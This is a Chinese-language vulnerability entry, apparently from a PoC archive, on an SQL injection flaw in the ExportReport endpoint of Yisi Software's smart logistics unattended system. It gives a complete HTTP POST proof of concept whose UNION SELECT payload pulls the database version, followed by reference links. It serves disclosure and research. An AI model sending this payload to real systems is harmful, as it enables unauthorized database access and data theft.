---
title: 易思软件-智能物流无人值守系统 ExportReport SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 易思软件智能物流无人值守系统
published: '2024-11-05'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/d64c1da3-1e6e-477a-ba23-a78f4ce5f1bd
biupoc_url: https://poc.biu.life/ti/HmxRXF5ML3cRRtiOJxZK8ah1azvSTPZ3vwYJteHCrpVgyu9Ts9804-B7W1Fq1YfIyS2YzMtTQMGDAi6r6f5SQ6GC8OMOb79pXN75uEd0OjdKr9gu4iTu0o85kOWBtkAPfTw8
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9F/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9FExportReport%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-5448.html
- https://www.sxxdckj.com/cms/a/tai-yuan-yi-si-ruan-jian-ji-shu-you-xian-gong-si-zhi-neng-wu-liu-wu-ren-zhi-shou-xi-tong-cun-zai-SQL-zhu-ru-lou-dong-CNVD-2023-99600.html
- https://cn-sec.com/archives/3414805.html
- https://cn-sec.com/archives/3358048.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-82960
- https://blog.csdn.net/xc_214/article/details/143566694
- https://www.yingjikeji.cn/sys-nd/672.html
- https://www.wlaqsys.com/archives/12868
- https://www.ddpoc.com/DVB-2024-8410.html
---

# 易思软件-智能物流无人值守系统 ExportReport SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HmxRXF5ML3cRRtiOJxZK8ah1azvSTPZ3vwYJteHCrpVgyu9Ts9804-B7W1Fq1YfIyS2YzMtTQMGDAi6r6f5SQ6GC8OMOb79pXN75uEd0OjdKr9gu4iTu0o85kOWBtkAPfTw8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：易思软件智能物流无人值守系统
- **收录日期**：2024-11-05
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /Sys_ReportFile/ExportReport HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.5672.127 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Connection: close
 
rep_Ids=1%27%29+UNION+ALL+SELECT+NULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2C@@VERSION%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL%2CNULL--+CdNX
```

独立文件：[`pocs/2024/2024_易思软件-智能物流无人值守系统-exportreport-sql注入漏洞.http`](../../pocs/2024/2024_易思软件-智能物流无人值守系统-exportreport-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/d64c1da3-1e6e-477a-ba23-a78f4ce5f1bd
- https://github.com/adysec/POC/blob/main/wpoc/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9F/%E6%98%93%E6%80%9D%E6%99%BA%E8%83%BD%E7%89%A9%E6%B5%81%E6%97%A0%E4%BA%BA%E5%80%BC%E5%AE%88%E7%B3%BB%E7%BB%9FExportReport%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-5448.html
- https://www.sxxdckj.com/cms/a/tai-yuan-yi-si-ruan-jian-ji-shu-you-xian-gong-si-zhi-neng-wu-liu-wu-ren-zhi-shou-xi-tong-cun-zai-SQL-zhu-ru-lou-dong-CNVD-2023-99600.html
- https://cn-sec.com/archives/3414805.html
- https://cn-sec.com/archives/3358048.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-82960
- https://blog.csdn.net/xc_214/article/details/143566694
- https://www.yingjikeji.cn/sys-nd/672.html
- https://www.wlaqsys.com/archives/12868
- https://www.ddpoc.com/DVB-2024-8410.html
